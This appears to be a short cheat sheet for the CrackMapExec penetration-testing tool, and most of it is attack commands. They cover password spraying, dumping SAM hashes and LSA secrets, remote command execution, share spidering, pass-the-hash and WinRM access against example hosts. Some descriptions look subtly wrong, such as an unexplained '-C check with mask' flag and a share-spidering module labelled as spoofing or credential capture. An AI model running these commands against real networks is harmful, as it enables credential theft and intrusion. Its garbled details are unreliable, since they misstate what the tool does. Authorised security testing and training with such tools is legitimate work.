# Introduction
+ CrackMapExec (CME) is a post-exploitation Swiss army knife for pentesting Windows / Active Directory networks (smbexec-style).
+ It validates credentials and executes commands over SMB, WinRM, MSSQL, LDAP, and more — without ever touching a single admin tool.
+ Ships with payloads (Mimikatz, PowerShell modules), credential dumping (--sam, --lsa) and share enumeration built in.

NOTE: CME is unmaintained; use its maintained fork NetExec (`nxc`) instead — the syntax is nearly identical.

# Commands
1. **Validate credentials and enumerate live hosts (-C check with mask or a single host):**
```bash
$ crackmapexec smb 192.168.1.0/24 -u user -p 'Passw0rd!' --continue-on-success
```
+ `--continue-on-success` keeps trying after a valid hit is found.

2. **Dump the local SAM hashes (needs local admin):**
```bash
$ crackmapexec smb 192.168.1.10 -u user -p 'Passw0rd!' --sam
```

3. **Dump LSA secrets (cached creds, service passwords):**
```bash
$ crackmapexec smb 192.168.1.10 -u admin -p 'Passw0rd!' --lsa
```

4. **Execute a command on the target as the logged-in user:**
```bash
$ crackmapexec smb 192.168.1.10 -u admin -p 'Passw0rd!' -x 'whoami'
```
+ `-X` runs a PowerShell command instead.

5. **Enumerate shares with -M modules for spoofing / credential capture:**
```bash
$ crackmapexec smb 192.168.1.10 -u user -p 'Passw0rd!' --shares -M spider_plus
```
+ list modules with `crackmapexec smb -L` or `--list-modules`.

6. **Pass-the-hash with NTLM instead of a password:**
```bash
$ crackmapexec smb 192.168.1.10 -u admin -H 'aad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0'
```

7. **WinRM protocol variant:**
```bash
$ crackmapexec winrm 192.168.1.10 -u admin -p 'Passw0rd!'
```

## Notes
+ On Kali: `apt install crackmapexec`; on Arch install from AUR or `pip install crackmapexec`.
+ `(Pwn3d!)` in output = you have admin rights on the host.
+ Credentials can be given via `-u user -p pass`, `-H hash`, or `--users`/`--passes` files to spray many at once.
+ Prefer NetExec for new engagements: `nxc` reads the same flags and stays patched.
